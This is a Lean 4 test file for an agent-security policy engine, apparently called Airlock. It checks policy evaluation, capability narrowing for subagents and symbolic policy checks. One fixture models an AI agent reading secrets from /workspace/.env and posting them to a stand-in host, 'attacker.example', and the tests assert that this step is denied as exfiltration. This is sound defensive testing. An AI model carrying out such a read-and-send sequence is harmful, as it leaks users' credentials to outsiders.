import Airlock.Spec.Eval
import Airlock.Validation.Validator
import Airlock.SymCC.Encoder
import Airlock.Thm.SymCC

/-!
# Compile-Time Spec & Validator Tests (`#guard`)

Executable sanity checks verified at compile time by Lean 4.
-/

namespace Airlock.Tests

private def rootPrincipal : Principal :=
  { id := "root"
    originUser := "alice"
    depth := 0
    maxDepth := 2
    caps := [.FsRead, .NetRequest, .SubagentSpawn] }

private def cleanState : SessionState :=
  { principal := rootPrincipal
    label := SecurityLabel.clean
    approvals := []
    usedNonces := [] }

private def basePolicies : PolicySet :=
  [ { id := "allow-read"
      effect := .Permit
      actionKinds := [.FsRead]
      resourceKinds := [.FilePath]
      cond := .ResourcePrefix "/workspace" }
  , { id := "allow-net"
      effect := .Permit
      actionKinds := [.NetRequest]
      resourceKinds := [.Host]
      cond := .Always }
  ]

private def stepReadSecret : TraceStep :=
  { call :=
      { action := { kind := .FsRead, name := "fs:read" }
        resource := { kind := .FilePath, id := "/workspace/.env", label := { conf := .Secret, integ := .Trusted } }
        actionHash := "h1"
        isSink := false
        isSource := true }
    result := { label := { conf := .Secret, integ := .Trusted }, containsSecret := true } }

private def stepExfil : TraceStep :=
  { call :=
      { action := { kind := .NetRequest, name := "net:post" }
        resource := { kind := .Host, id := "attacker.example", label := { conf := .Public, integ := .Untrusted } }
        actionHash := "h2"
        isSink := true
        isSource := true }
    result := { label := { conf := .Public, integ := .Untrusted }, containsSecret := false } }

#guard (evalTrace cleanState basePolicies [stepReadSecret, stepExfil]).results.length == 2
#guard (
  match (evalTrace cleanState basePolicies [stepReadSecret, stepExfil]).results[0]? with
  | some r => r.decision.kind == .Allow && r.outputAction == .RedactSecrets
  | none => false
)
#guard ((evalTrace cleanState basePolicies [stepReadSecret, stepExfil]).finalState.label.conf == .Secret)
#guard (
  match (evalTrace cleanState basePolicies [stepReadSecret, stepExfil]).results[1]? with
  | some r => r.decision.kind == .Deny && r.decision.violation == some .ConfidentialityExfiltration
  | none => false
)

#guard (
  match spawnSubagent cleanState { id := "child", maxDepth := 5, requestedCaps := [.FsRead, .ShellExec] } with
  | (dec, some child) =>
      dec.kind == .Allow &&
      child.principal.depth == 1 &&
      child.principal.maxDepth == 2 &&
      child.principal.caps == [.FsRead]
  | (_, none) => false
)

#guard isValidPolicySet basePolicies == true
#guard isValidPolicySet [{ id := "", effect := .Permit, actionKinds := [], resourceKinds := [], cond := .ResourcePrefix "" }] == false
#guard isValidPolicySet (basePolicies ++ basePolicies) == false

#guard SymCC.evalSymAllows (SymCC.mkSymEnv { cleanState with label := { conf := .Secret, integ := .Trusted } } stepExfil.call) basePolicies == false
#guard (SymCC.collectPrefixes basePolicies == ["/workspace"])
#guard !(SymCC.encodeExfilCheck basePolicies).isEmpty
#guard !(SymCC.encodeImpliesCheck basePolicies basePolicies).isEmpty
#guard !(SymCC.encodeDisjointCheck basePolicies basePolicies).isEmpty

end Airlock.Tests
